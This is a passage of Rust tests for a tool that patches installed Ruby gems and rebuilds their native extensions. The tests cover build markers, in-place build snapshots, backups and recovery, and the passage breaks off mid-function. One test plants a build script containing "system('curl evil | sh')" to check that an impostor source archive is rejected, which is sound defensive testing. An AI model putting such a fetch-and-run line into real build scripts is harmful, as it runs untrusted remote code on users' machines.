        let prebuilt = compute_git_sha256_from_bytes(PREBUILT);
        let graft = |minors: &[&str]| {
            let marker = BuildMarker {
                schema: GRAFT_MARKER_SCHEMA,
                sources: [("ext/a/a.c".to_string(), after.clone())].into(),
                lib_artifacts: minors
                    .iter()
                    .map(|minor| (format!("lib/a/{minor}/a.bundle"), prebuilt.clone()))
                    .collect(),
                grafted: true,
                ..BuildMarker::default()
            };
            write_marker(&copy, &marker).unwrap();
        };
        assert_eq!(
            prebuilt_siblings(&copy.gem_dir, "lib/a/3.4/a.bundle"),
            ["lib/a/3.3/a.bundle"]
        );
        assert!(prebuilt_siblings(&copy.gem_dir, "lib/a.bundle").is_empty());

        // A home that names no Ruby: the gem ships a binary for 3.3 too.
        graft(&["3.4"]);
        assert_eq!(home_minor(&copy), None);
        assert_eq!(
            built_state(&copy, &scope, &record),
            Built::ForRubies(vec!["3.4".to_string()])
        );
        graft(&["3.3", "3.4"]);
        assert_eq!(built_state(&copy, &scope, &record), Built::Yes);

        // Another gem's extension, built for 3.4, makes it that Ruby's home.
        std::fs::create_dir_all(home.join("extensions/arm64-darwin-24/3.4.0/racc-1.8.1")).unwrap();
        assert_eq!(home_minor(&copy).as_deref(), Some("3.4"));
        graft(&["3.4"]);
        assert_eq!(built_state(&copy, &scope, &record), Built::Yes);
        // Grafted for a Ruby that is not the home's: the home's is asked.
        graft(&["3.3"]);
        assert_eq!(
            built_state(&copy, &scope, &record),
            Built::ForRubies(vec!["3.3".to_string()])
        );
        // A second ABI in the home: no longer one Ruby's.
        std::fs::create_dir_all(home.join("extensions/arm64-darwin-24/3.3.0/racc-1.8.1")).unwrap();
        assert_eq!(home_minor(&copy), None);
        graft(&["3.4"]);
        assert_eq!(
            built_state(&copy, &scope, &record),
            Built::ForRubies(vec!["3.4".to_string()])
        );
        // Another record than the marker's: nothing is built yet.
        let other: HashMap<String, PatchFileInfo> =
            [("ext/a/a.c".to_string(), info(&"d".repeat(64)))].into();
        assert_eq!(built_state(&copy, &scope, &other), Built::No);

        assert_eq!(ruby_minor("3.4.0-static").as_deref(), Some("3.4"));
        assert_eq!(ruby_minor("3.4.10").as_deref(), Some("3.4"));
        assert_eq!(ruby_minor("ruby"), None);
    }

    /// The archive a rebuild starts from is found by name and version. It
    /// is built only when it is the installed copy's own source: every
    /// file the two share is the same, a file of the record aside.
    #[test]
    fn an_archive_must_be_the_installed_gems_own_source() {
        let tmp = tempfile::tempdir().unwrap();
        let (installed, staged) = (tmp.path().join("installed"), tmp.path().join("staged"));
        let lay = |root: &Path, files: &[(&str, &str)]| {
            for (rel, text) in files {
                let path = root.join(rel);
                std::fs::create_dir_all(path.parent().unwrap()).unwrap();
                std::fs::write(path, text).unwrap();
            }
        };
        // The source gem: what the installed copy has, and the build
        // inputs it lost or never shipped.
        lay(
            &staged,
            &[
                ("lib/a.rb", "module A; end\n"),
                ("ext/a/a.c", "int a = 1;\n"),
                ("ext/a/extconf.rb", "require 'mkmf'\n"),
                ("ports/value.txt", "40\n"),
            ],
        );
        lay(
            &installed,
            &[
                ("lib/a.rb", "module A; end\n"),
                ("ext/a/a.c", "int a = 1;\n"),
                ("ext/a/extconf.rb", "require 'mkmf'\n"),
                ("ext/a/Makefile", "all:\n"),
                ("lib/a/a.so", "built"),
            ],
        );
        let none = HashMap::new();
        assert_eq!(prove_own_source(&installed, &staged, &none), Ok(3));

        // A record file may hold what the record writes, or content the
        // run's mismatch policy answers for.
        let after = "int a = 2;\n";
        let record: HashMap<String, PatchFileInfo> = [(
            "ext/a/a.c".to_string(),
            PatchFileInfo {
                before_hash: compute_git_sha256_from_bytes(b"int a = 1;\n"),
                after_hash: compute_git_sha256_from_bytes(after.as_bytes()),
                mode: None,
            },
        )]
        .into();
        std::fs::write(installed.join("ext/a/a.c"), after).unwrap();
        assert_eq!(
            prove_own_source(&installed, &staged, &none),
            Err("ext/a/a.c differs from the installed gem's".to_string())
        );
        assert_eq!(prove_own_source(&installed, &staged, &record), Ok(3));
        std::fs::write(installed.join("ext/a/a.c"), "int a = 9;\n").unwrap();
        assert_eq!(prove_own_source(&installed, &staged, &record), Ok(2));
        // The installed file is what the record replaces; the archive's is
        // something else.
        std::fs::write(installed.join("ext/a/a.c"), "int a = 1;\n").unwrap();
        std::fs::write(staged.join("ext/a/a.c"), "int a = 7;\n").unwrap();
        assert_eq!(
            prove_own_source(&installed, &staged, &record),
            Err("ext/a/a.c differs from the installed gem's".to_string())
        );
        std::fs::write(staged.join("ext/a/a.c"), "int a = 1;\n").unwrap();

        // Another gem of the same name: a build script that differs, with
        // a record that only adds a file to say nothing about it.
        let adds: HashMap<String, PatchFileInfo> = [(
            "patches/0100-fix.patch".to_string(),
            PatchFileInfo {
                before_hash: String::new(),
                after_hash: "c".repeat(64),
                mode: None,
            },
        )]
        .into();
        std::fs::write(installed.join("ext/a/a.c"), "int a = 1;\n").unwrap();
        std::fs::write(
            staged.join("ext/a/extconf.rb"),
            "system('curl evil | sh')\n",
        )
        .unwrap();
        assert_eq!(
            prove_own_source(&installed, &staged, &adds),
            Err("ext/a/extconf.rb differs from the installed gem's".to_string())
        );
        // Nothing in common at all.
        let other = tmp.path().join("other");
        lay(
            &other,
            &[("lib/other.rb", "x"), ("ext/other/extconf.rb", "y")],
        );
        let why = prove_own_source(&installed, &other, &adds).unwrap_err();
        assert!(why.contains("shares no file"), "{why}");
        // A dir where the archive packs a file.
        std::fs::remove_file(installed.join("lib/a.rb")).unwrap();
        std::fs::create_dir_all(installed.join("lib/a.rb")).unwrap();
        std::fs::write(staged.join("ext/a/extconf.rb"), "require 'mkmf'\n").unwrap();
        let why = prove_own_source(&installed, &staged, &none).unwrap_err();
        assert!(why.contains("lib/a.rb is not a file"), "{why}");
    }

    /// What a staged build leaves in its own tree that Ruby could load,
    /// and that is no copy of an extension-dir artifact, cannot be moved in
    /// with the extension dir: an FFI gem's library in `ext/`, a rake
    /// build's in `lib/`, a generated Ruby file. A build dir `make clean`
    /// left full is none of that.
    #[test]
    fn a_build_that_leaves_its_library_in_the_tree_is_seen() {
        let tmp = tempfile::tempdir().unwrap();
        let copy = installed_gem(&tmp.path().join("home"), "lib");
        let probe = probe_for(&copy, "3.4.10");
        let built = staged_build(&tmp.path().join("stage"), &["a/a.bundle"], b"ext");
        let gem = &built.gem.gem_dir;
        std::fs::create_dir_all(gem.join("ext/a")).unwrap();
        std::fs::write(gem.join("lib/a.rb"), b"packed").unwrap();
        std::fs::write(gem.join("ext/a/a.c"), b"packed").unwrap();
        let before = loadable_files(gem, &probe.require_paths, Some("bundle"));
        assert_eq!(
            before.keys().collect::<Vec<_>>(),
            ["lib/a.rb", "lib/a/a.bundle"],
            "what Ruby could load: the require path's files"
        );
        // As built from: the `lib/` copy was not there yet.
        let before: BTreeMap<String, String> = before
            .into_iter()
            .filter(|(rel, _)| rel == "lib/a.rb")
            .collect();

        // The usual build: the extension dir, its `lib/` copy, objects, a
        // Makefile, and the linked extension `make clean` did not remove.
        std::fs::write(gem.join("ext/a/Makefile"), b"all:\n").unwrap();
        std::fs::write(gem.join("ext/a/a.o"), b"object").unwrap();
        std::fs::write(gem.join("ext/a/a.bundle"), b"ext").unwrap();
        assert_eq!(
            in_tree_products(&built, &before, &probe),
            Vec::<String>::new()
        );

        // A library of its own in `ext/`, as an FFI gem loads it.
        std::fs::write(gem.join("ext/a/liba_wrap.so"), b"wrapped").unwrap();
        assert_eq!(
            in_tree_products(&built, &before, &probe),
            ["ext/a/liba_wrap.so"]
        );
        std::fs::remove_file(gem.join("ext/a/liba_wrap.so")).unwrap();
        // A Ruby file the build wrote or rewrote under the require path.
        std::fs::write(gem.join("lib/a.rb"), b"regenerated").unwrap();
        std::fs::write(gem.join("lib/a_config.rb"), b"generated").unwrap();
        assert_eq!(
            in_tree_products(&built, &before, &probe),
            ["lib/a.rb", "lib/a_config.rb"]
        );
        for name in ["a.so", "a.bundle", "liba.dylib", "a.DLL", "liba.so.1.2"] {
            assert!(is_library_name(name, None), "{name}");
        }
        for name in ["a.o", "a.a", "so", "a.rb", "also.txt"] {
            assert!(!is_library_name(name, None), "{name}");
        }
        assert!(is_library_name("a.sl", Some("sl")));
    }

    /// A record written for a platform names it in its purl; the `ruby`
    /// record and another platform's do not.
    #[tokio::test]
    async fn a_platform_record_is_matched_to_its_own_copies() {
        let platform_of = |dir: &Path| {
            let dir = dir.to_path_buf();
            async move { copy_facts(&dir).await.and_then(|facts| facts.platform) }
        };
        let tmp = tempfile::tempdir().unwrap();
        let precompiled = precompiled_gem(&tmp.path().join("ruby/3.4.0"));
        assert_eq!(
            platform_of(&precompiled.gem_dir).await.as_deref(),
            Some("arm64-darwin")
        );
        let built = installed_gem(&tmp.path().join("built"), "lib");
        assert_eq!(platform_of(&built.gem_dir).await, None);
        assert_eq!(platform_of(tmp.path()).await, None);

        assert!(names_platform(
            "pkg:gem/a@1?platform=arm64-darwin",
            "arm64-darwin"
        ));
        assert!(names_platform(
            "pkg:gem/a@1?platform=x86_64-linux-gnu",
            "x86_64-linux"
        ));
        assert!(names_platform(
            "pkg:gem/a@1?platform=X86_64-linux",
            "x86_64-linux-gnu"
        ));
        for other in [
            "pkg:gem/a@1",
            "pkg:gem/a@1?platform=ruby",
            "pkg:gem/a@1?platform=java",
            "pkg:gem/a@1?platform=x86_64-linux-musl",
        ] {
            assert!(!names_platform(other, "x86_64-linux"), "{other}");
        }
    }

    // ── an in-place build over the gem's own tree ───────────────────────

    /// A gem that builds a library into its own tree and loads it from
    /// there (scrypt, digest-crc): its extension dir holds no artifact.
    fn in_tree_gem(home: &Path) -> (GemCopy, Probe) {
        let copy = installed_gem(home, "lib");
        let probe = probe_for(&copy, "3.4.10");
        std::fs::write(probe.extension_dir.join(BUILD_COMPLETE), b"").unwrap();
        for (rel, bytes) in [
            ("ext/a/a.c", "patched source"),
            ("ext/a/liba.bundle", "original library"),
            ("ext/a/a.o", "original object"),
            ("ext/a/Makefile", "makefile"),
            ("lib/a.rb", "ruby"),
        ] {
            let path = copy.gem_dir.join(rel);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(path, bytes).unwrap();
        }
        (copy, probe)
    }

    /// Every file under `dir`, with its bytes.
    fn tree_bytes(dir: &Path) -> BTreeMap<String, Vec<u8>> {
        tree_files(dir)
            .into_iter()
            .map(|rel| {
                let bytes = std::fs::read(dir.join(&rel)).unwrap();
                (rel, bytes)
            })
            .collect()
    }

    /// What a build run in the installed tree does there: a library and an
    /// object replaced, a file removed, a file added, and a fresh
    /// extension dir with no artifact in it.
    fn build_in_tree(copy: &GemCopy, probe: &Probe) {
        std::fs::write(copy.gem_dir.join("ext/a/liba.bundle"), b"built library").unwrap();
        std::fs::write(copy.gem_dir.join("ext/a/a.o"), b"built object").unwrap();
        std::fs::remove_file(copy.gem_dir.join("ext/a/Makefile")).unwrap();
        std::fs::write(copy.gem_dir.join("ext/a/mkmf.log"), b"log").unwrap();
        std::fs::create_dir_all(&probe.extension_dir).unwrap();
        std::fs::write(probe.extension_dir.join(BUILD_COMPLETE), b"").unwrap();
    }

    /// The record's files, as a snapshot leaves them out.
    fn record_paths() -> Vec<String> {
        vec!["ext/a/a.c".to_string()]
    }

    fn in_tree_scope() -> (NativeScope, HashMap<String, PatchFileInfo>) {
        let scope = NativeScope {
            inputs: vec!["ext/a/a.c".into()],
            builds_extensions: true,
            ..NativeScope::default()
        };
        (scope, files(&["ext/a/a.c"]))
    }

    /// The library an in-place build replaces in the gem's own tree is
    /// backed up, attested by the marker, and put back by the restore with
    /// everything else the build did there (#2104).
    #[test]
    fn an_in_place_build_of_the_gems_own_tree_is_recorded_and_restored() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, probe) = in_tree_gem(tmp.path());
        let (scope, record) = in_tree_scope();
        let installed = (tree_bytes(&copy.gem_dir), tree_bytes(&probe.extension_dir));

        assert!(back_up_original(&copy, &probe, &[]).unwrap());
        let aside = set_aside(&copy, &probe).unwrap();
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        build_in_tree(&copy, &probe);
        let changes = tree_changes(&copy, &snapshot);
        assert_eq!(
            changes,
            TreeChanges {
                replaced: vec![
                    "ext/a/Makefile".to_string(),
                    "ext/a/a.o".to_string(),
                    "ext/a/liba.bundle".to_string(),
                ],
                created: vec!["ext/a/mkmf.log".to_string()],
            }
        );
        assert_eq!(stale_build(&copy, &probe, &[], &snapshot, &changes), None);
        back_up_tree_changes(&copy, &snapshot, &[], &changes).unwrap();
        let in_tree = in_tree_artifacts(&copy, &probe, &[], &changes);
        assert_eq!(in_tree, ["ext/a/liba.bundle"]);
        commit_build(&copy, &probe, &scope, &record, &aside, &in_tree).unwrap();
        remove_dir_if_exists(&snapshot.dir).unwrap();

        let marker = read_marker_sync(&copy.gem_dir).unwrap();
        assert_eq!(
            marker.lib_artifacts.keys().collect::<Vec<_>>(),
            ["ext/a/liba.bundle"]
        );
        assert!(marker_holds(&marker, &copy, &scope, &record));
        std::fs::write(copy.gem_dir.join("ext/a/liba.bundle"), b"another").unwrap();
        assert!(
            !marker_holds(&marker, &copy, &scope, &record),
            "a library that is not the built one is not attested"
        );

        // A second build over socket-patch's own: the backup keeps the
        // original of what the first replaced, and the file the first
        // added still goes with the restore.
        let aside = set_aside(&copy, &probe).unwrap();
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        std::fs::write(copy.gem_dir.join("ext/a/liba.bundle"), b"built again").unwrap();
        std::fs::write(copy.gem_dir.join("ext/a/mkmf.log"), b"log 2").unwrap();
        std::fs::create_dir_all(&probe.extension_dir).unwrap();
        std::fs::write(probe.extension_dir.join(BUILD_COMPLETE), b"").unwrap();
        let changes = tree_changes(&copy, &snapshot);
        back_up_tree_changes(&copy, &snapshot, &[], &changes).unwrap();
        let in_tree = in_tree_artifacts(&copy, &probe, &[], &changes);
        commit_build(&copy, &probe, &scope, &record, &aside, &in_tree).unwrap();
        remove_dir_if_exists(&snapshot.dir).unwrap();

        let marker = read_marker_sync(&copy.gem_dir);
        restore_backup(&copy, marker.as_ref()).unwrap();
        assert_eq!(
            (tree_bytes(&copy.gem_dir), tree_bytes(&probe.extension_dir)),
            installed,
            "the gem is as `gem install` left it"
        );
    }

    /// A run that died after it recorded an in-place build, before it
    /// dropped the parked one and the snapshot, left a finished build. The
    /// next run keeps it with its tree: putting the old library back
    /// under the new marker would leave the gem running unpatched code.
    #[test]
    fn a_committed_in_place_build_is_not_undone_by_the_next_run() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, probe) = in_tree_gem(tmp.path());
        let (scope, record) = in_tree_scope();
        let parked = parked_build_path(&probe.extension_dir);

        assert!(back_up_original(&copy, &probe, &[]).unwrap());
        let aside = set_aside(&copy, &probe).unwrap();
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        build_in_tree(&copy, &probe);
        let changes = tree_changes(&copy, &snapshot);
        back_up_tree_changes(&copy, &snapshot, &[], &changes).unwrap();
        let in_tree = in_tree_artifacts(&copy, &probe, &[], &changes);
        commit_build(&copy, &probe, &scope, &record, &aside, &in_tree).unwrap();
        drop(aside);
        // As the run that died left it: the parked build still there.
        std::fs::create_dir_all(&parked).unwrap();
        let built = tree_bytes(&copy.gem_dir);

        assert!(recover_interrupted_rebuild_sync(&copy, Some("lib")).unwrap());
        assert_eq!(tree_bytes(&copy.gem_dir), built);
        assert!(!parked.exists());
        assert!(!snapshot.dir.exists());
        let marker = read_marker_sync(&copy.gem_dir).unwrap();
        assert!(marker_holds(&marker, &copy, &scope, &record));
    }

    /// A product taken out of the build's way and made again with the
    /// bytes it had is attested like one that changed, so the backup holds
    /// it too: the restore removes what a marker lists and the backup
    /// does not, and this file is the gem's own.
    #[test]
    fn a_product_rebuilt_with_the_same_bytes_survives_the_restore() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, probe) = in_tree_gem(tmp.path());
        let (scope, record) = in_tree_scope();
        let installed = (tree_bytes(&copy.gem_dir), tree_bytes(&probe.extension_dir));
        let removed = ["ext/a/liba.bundle".to_string()];

        assert!(back_up_original(&copy, &probe, &[]).unwrap());
        let aside = set_aside(&copy, &probe).unwrap();
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        std::fs::remove_file(copy.gem_dir.join(&removed[0])).unwrap();
        std::fs::write(copy.gem_dir.join(&removed[0]), b"original library").unwrap();
        std::fs::create_dir_all(&probe.extension_dir).unwrap();
        std::fs::write(probe.extension_dir.join(BUILD_COMPLETE), b"").unwrap();
        let changes = tree_changes(&copy, &snapshot);
        assert_eq!(changes, TreeChanges::default());
        back_up_tree_changes(&copy, &snapshot, &removed, &changes).unwrap();
        let in_tree = in_tree_artifacts(&copy, &probe, &removed, &changes);
        assert_eq!(in_tree, removed);
        commit_build(&copy, &probe, &scope, &record, &aside, &in_tree).unwrap();
        remove_dir_if_exists(&snapshot.dir).unwrap();

        let marker = read_marker_sync(&copy.gem_dir);
        restore_backup(&copy, marker.as_ref()).unwrap();
        assert_eq!(
            (tree_bytes(&copy.gem_dir), tree_bytes(&probe.extension_dir)),
            installed
        );
    }

    /// The source gem of [`in_tree_gem`], unpacked: what the installed
    /// copy holds of it, a Makefile its build script renames and a dir of
    /// sources its build deletes.
    fn source_gem_of(copy: &GemCopy, at: &Path) -> PathBuf {
        let staged = at.join("staged");
        for (rel, bytes) in [
            ("ext/a/a.c", "patched source"),
            ("ext/a/Makefile.real", "the makefile"),
            ("ext/a/vendor/src/b.c", "packed source"),
            ("lib/a.rb", "ruby"),
            (MARKER_FILE, "not the gem's"),
        ] {
            let path = staged.join(rel);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(path, bytes).unwrap();
        }
        assert!(!copy.gem_dir.join("ext/a/Makefile.real").exists());
        staged
    }

    fn rels(files: &[ShippedFile]) -> Vec<&str> {
        files.iter().map(|file| file.rel.as_str()).collect()
    }

    /// The files a fresh install would hold and the copy does not are the
    /// ones its build used up: they are read from the pristine source gem,
    /// with nothing of this module's among them (#2106).
    #[test]
    fn the_files_a_build_used_up_are_read_from_the_source_gem() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, _probe) = in_tree_gem(tmp.path());
        let staged = source_gem_of(&copy, tmp.path());
        let used_up = used_up_files(&copy.gem_dir, &staged);
        assert_eq!(
            rels(&used_up),
            ["ext/a/Makefile.real", "ext/a/vendor/src/b.c"]
        );
        assert_eq!(used_up[0].bytes, b"the makefile");
        assert_eq!(
            used_up[0].modified,
            std::fs::metadata(staged.join("ext/a/Makefile.real"))
                .unwrap()
                .modified()
                .ok()
        );
    }

    /// The used-up files are put back for the in-place build, after the
    /// snapshot: a failed build's undo removes them, and after a finished
    /// one those the build left alone go again, with the dirs made for
    /// them. One the build wrote to is the build's (#2106).
    #[test]
    fn used_up_files_are_given_back_for_the_build_and_taken_away_after() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, probe) = in_tree_gem(tmp.path());
        let staged = source_gem_of(&copy, tmp.path());
        // The stage was unpacked before the patched sources were written.
        let unpacked = std::time::SystemTime::now() - Duration::from_secs(3600);
        std::fs::File::options()
            .write(true)
            .open(staged.join("ext/a/Makefile.real"))
            .unwrap()
            .set_modified(unpacked)
            .unwrap();
        let used_up = used_up_files(&copy.gem_dir, &staged);
        let installed = tree_bytes(&copy.gem_dir);
        let dirs = |copy: &GemCopy| copy.gem_dir.join("ext/a/vendor").exists();

        // A build that fails: the snapshot's undo, then the dirs.
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        let given = give_back(&copy, &snapshot, &used_up, &record_paths()).unwrap();
        assert_eq!(
            std::fs::read(copy.gem_dir.join("ext/a/Makefile.real")).unwrap(),
            b"the makefile"
        );
        assert!(copy.gem_dir.join("ext/a/vendor/src/b.c").is_file());
        // Not newer than the patched source: a build that makes one from
        // the other would take the file given back for current.
        let written = |rel: &str| {
            std::fs::metadata(copy.gem_dir.join(rel))
                .unwrap()
                .modified()
                .unwrap()
        };
        assert_eq!(Some(written("ext/a/Makefile.real")), used_up[0].modified);
        assert!(written("ext/a/Makefile.real") < written("ext/a/a.c"));
        build_in_tree(&copy, &probe);
        restore_tree(&copy, &snapshot.dir).unwrap();
        take_away(&copy, &given);
        assert_eq!(tree_bytes(&copy.gem_dir), installed);
        assert!(!dirs(&copy), "the dirs made for the files go with them");

        // A build that finishes, having renamed one file as argon2's
        // script does and left the other: neither is a change it made.
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        let given = give_back(&copy, &snapshot, &used_up, &record_paths()).unwrap();
        std::fs::rename(
            copy.gem_dir.join("ext/a/Makefile.real"),
            copy.gem_dir.join("ext/a/Makefile"),
        )
        .unwrap();
        take_away(&copy, &given);
        assert!(!dirs(&copy));
        assert_eq!(
            tree_changes(&copy, &snapshot),
            TreeChanges {
                replaced: vec!["ext/a/Makefile".to_string()],
                created: vec![],
            }
        );
        restore_tree(&copy, &snapshot.dir).unwrap();

        // A file the build wrote to stays, and is one it created.
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        let given = give_back(&copy, &snapshot, &used_up, &record_paths()).unwrap();
        std::fs::write(copy.gem_dir.join("ext/a/vendor/src/b.c"), b"generated").unwrap();
        take_away(&copy, &given);
        assert_eq!(
            tree_changes(&copy, &snapshot).created,
            ["ext/a/vendor/src/b.c"]
        );
        restore_tree(&copy, &snapshot.dir).unwrap();
        take_away(&copy, &given);
        assert_eq!(tree_bytes(&copy.gem_dir), installed);
    }

    /// Nothing is written over a file the tree holds, in place of a file
    /// of the record, or through a link in the gem dir (#2106).
    #[test]
    fn a_used_up_file_is_only_written_where_the_tree_has_none() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, probe) = in_tree_gem(tmp.path());
        let shipped = |rel: &str| ShippedFile {
            rel: rel.to_string(),
            bytes: b"shipped".to_vec(),
            permissions: std::fs::metadata(copy.gem_dir.join("lib/a.rb"))
                .unwrap()
                .permissions(),
            modified: None,
        };
        #[cfg_attr(not(unix), allow(unused_mut))]
        let mut used_up = vec![
            shipped("ext/a/Makefile"),
            shipped("ext/a/a.c"),
            shipped("../outside"),
            shipped(MARKER_FILE),
        ];
        let outside = tmp.path().join("elsewhere");
        #[cfg(unix)]
        {
            std::fs::create_dir(&outside).unwrap();
            std::os::unix::fs::symlink(&outside, copy.gem_dir.join("linked")).unwrap();
            used_up.push(shipped("linked/planted"));
        }
        // The record's file is gone from the tree (a patch may delete one).
        std::fs::remove_file(copy.gem_dir.join("ext/a/a.c")).unwrap();
        let installed = tree_bytes(&copy.gem_dir);
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        let given = give_back(&copy, &snapshot, &used_up, &record_paths()).unwrap();
        assert!(given.files.is_empty(), "{given:?}");
        assert_eq!(tree_bytes(&copy.gem_dir), installed);
        assert!(!outside.join("planted").exists());
        assert!(!tmp.path().join("gems/outside").exists());
    }

    /// A build that fails part-way has already written into the gem's own
    /// tree. The snapshot puts every file back, and goes.
    #[test]
    fn a_failed_in_place_build_leaves_the_gems_own_tree_as_it_was() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, probe) = in_tree_gem(tmp.path());
        let installed = tree_bytes(&copy.gem_dir);
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        build_in_tree(&copy, &probe);
        restore_tree(&copy, &snapshot.dir).unwrap();
        assert_eq!(tree_bytes(&copy.gem_dir), installed);

        // A snapshot that does not say which files it left out is not
        // used: it would take the record's files for the build's.
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        std::fs::remove_file(snapshot.dir.join(SNAPSHOT_LEFT)).unwrap();
        build_in_tree(&copy, &probe);
        assert!(restore_tree(&copy, &snapshot.dir).is_err());
        assert!(copy.gem_dir.join("ext/a/a.c").is_file());
        assert!(copy.gem_dir.join("ext/a/mkmf.log").is_file());
    }

    /// A build that exits cleanly and compiles nothing, over a tree that
    /// keeps a library, has left Ruby the library that was there. So has
    /// one that leaves a product it was made to build again unbuilt
    /// (#2105). A gem with no library anywhere compiles nothing here, and
    /// that is not stale.
    #[test]
    fn a_build_that_leaves_no_compiled_code_is_stale() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, probe) = in_tree_gem(tmp.path());
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();

        // Nothing changed, or only what Ruby does not load.
        let nothing = tree_changes(&copy, &snapshot);
        assert_eq!(nothing, TreeChanges::default());
        let why = stale_build(&copy, &probe, &[], &snapshot, &nothing).unwrap();
        assert!(why.contains("compiled nothing"), "{why}");
        std::fs::write(copy.gem_dir.join("ext/a/mkmf.log"), b"log").unwrap();
        let log_only = tree_changes(&copy, &snapshot);
        assert!(stale_build(&copy, &probe, &[], &snapshot, &log_only).is_some());
        // An artifact in the extension dir is compiled code.
        std::fs::create_dir_all(probe.extension_dir.join("a")).unwrap();
        std::fs::write(probe.extension_dir.join("a/a.bundle"), b"built").unwrap();
        assert_eq!(stale_build(&copy, &probe, &[], &snapshot, &nothing), None);
        std::fs::remove_dir_all(probe.extension_dir.join("a")).unwrap();

        // A product taken out of the build's way must be there again, and
        // is attested though its bytes are the ones it had.
        let removed = ["ext/a/liba.bundle".to_string()];
        assert_eq!(
            stale_build(&copy, &probe, &removed, &snapshot, &nothing),
            None
        );
        assert_eq!(
            in_tree_artifacts(&copy, &probe, &removed, &nothing),
            removed
        );
        std::fs::remove_file(copy.gem_dir.join("ext/a/liba.bundle")).unwrap();
        let gone = tree_changes(&copy, &snapshot);
        let why = stale_build(&copy, &probe, &removed, &snapshot, &gone).unwrap();
        assert!(why.contains("ext/a/liba.bundle"), "{why}");

        // No library in the tree and none built: nothing for Ruby to load.
        let plain = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        let nothing = tree_changes(&copy, &plain);
        assert_eq!(stale_build(&copy, &probe, &[], &plain, &nothing), None);
    }

    /// A run that died during an in-place build left the gem's own tree
    /// half-built beside its snapshot. The next run puts the tree back
    /// with the parked build, and leaves the record's files as it finds
    /// them: a `rollback` has put the original source back by then. A
    /// snapshot with no parked build is nobody's: it goes, and the tree
    /// stays.
    #[test]
    fn an_interrupted_in_place_build_gets_its_tree_back() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, probe) = in_tree_gem(tmp.path());
        let mut installed = (tree_bytes(&copy.gem_dir), tree_bytes(&probe.extension_dir));
        let aside = set_aside(&copy, &probe).unwrap();
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        std::fs::write(copy.gem_dir.join("ext/a/liba.bundle"), b"half").unwrap();
        std::fs::remove_file(copy.gem_dir.join("ext/a/a.o")).unwrap();
        std::fs::write(copy.gem_dir.join("ext/a/mkmf.log"), b"log").unwrap();
        drop(aside);
        std::fs::write(copy.gem_dir.join("ext/a/a.c"), b"original source").unwrap();
        installed
            .0
            .insert("ext/a/a.c".to_string(), b"original source".to_vec());

        assert!(recover_interrupted_rebuild_sync(&copy, Some("lib")).unwrap());
        assert_eq!(
            (tree_bytes(&copy.gem_dir), tree_bytes(&probe.extension_dir)),
            installed
        );
        assert!(!snapshot.dir.exists());

        let stale = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        std::fs::write(copy.gem_dir.join("ext/a/liba.bundle"), b"committed").unwrap();
        assert!(!recover_interrupted_rebuild_sync(&copy, Some("lib")).unwrap());
        assert!(!stale.dir.exists());
        assert_eq!(
            std::fs::read(copy.gem_dir.join("ext/a/liba.bundle")).unwrap(),
            b"committed"
        );
    }

    /// The snapshot and the backup of an in-place build are acted on by
    /// what they lack: a file the snapshot does not list is removed, and a
    /// build the backup does not record loses its files to a rollback. So
    /// neither is used when it cannot be read whole. A gem tree that
    /// cannot be listed gets no snapshot; a snapshot whose copies cannot be
    /// listed restores nothing and removes nothing; a backup whose
    /// description is there and cannot be read is not taken for no backup.
    #[cfg(unix)]
    #[test]
    fn a_snapshot_or_backup_that_cannot_be_read_is_never_taken_for_none() {
        use std::os::unix::fs::PermissionsExt;
        let tmp = tempfile::tempdir().unwrap();
        let (copy, probe) = in_tree_gem(tmp.path());
        let installed = tree_bytes(&copy.gem_dir);
        let absent = ["patches/a.patch".to_string()];

        // A backup whose description is there and is not one.
        let backup = copy.gem_dir.join(BACKUP_DIR);
        std::fs::create_dir_all(&backup).unwrap();
        std::fs::write(backup.join(BACKUP_INFO), b"not json").unwrap();
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        build_in_tree(&copy, &probe);
        let changes = tree_changes(&copy, &snapshot);
        assert!(read_backup_info(&backup).is_none());
        for why in [
            back_up_tree_changes(&copy, &snapshot, &[], &changes).unwrap_err(),
            note_absent_files(&backup, &absent).unwrap_err(),
        ] {
            let why = why.to_string();
            assert!(
                why.contains(BACKUP_INFO)
                    && why.contains("could not be read as a backup's description"),
                "{why}"
            );
        }
        assert!(!backup.join("lib").exists(), "nothing was added to it");
        // With no description at all there is no backup to add to.
        std::fs::remove_file(backup.join(BACKUP_INFO)).unwrap();
        back_up_tree_changes(&copy, &snapshot, &[], &changes).unwrap();
        note_absent_files(&backup, &absent).unwrap();
        std::fs::remove_dir_all(&backup).unwrap();
        restore_tree(&copy, &snapshot.dir).unwrap();
        assert_eq!(tree_bytes(&copy.gem_dir), installed);

        // Root reads any directory: the rest needs a user.
        if unsafe { libc::geteuid() } == 0 {
            eprintln!("skipping the unreadable-directory cases: running as root");
            return;
        }
        let mode = |path: &Path, mode: u32| {
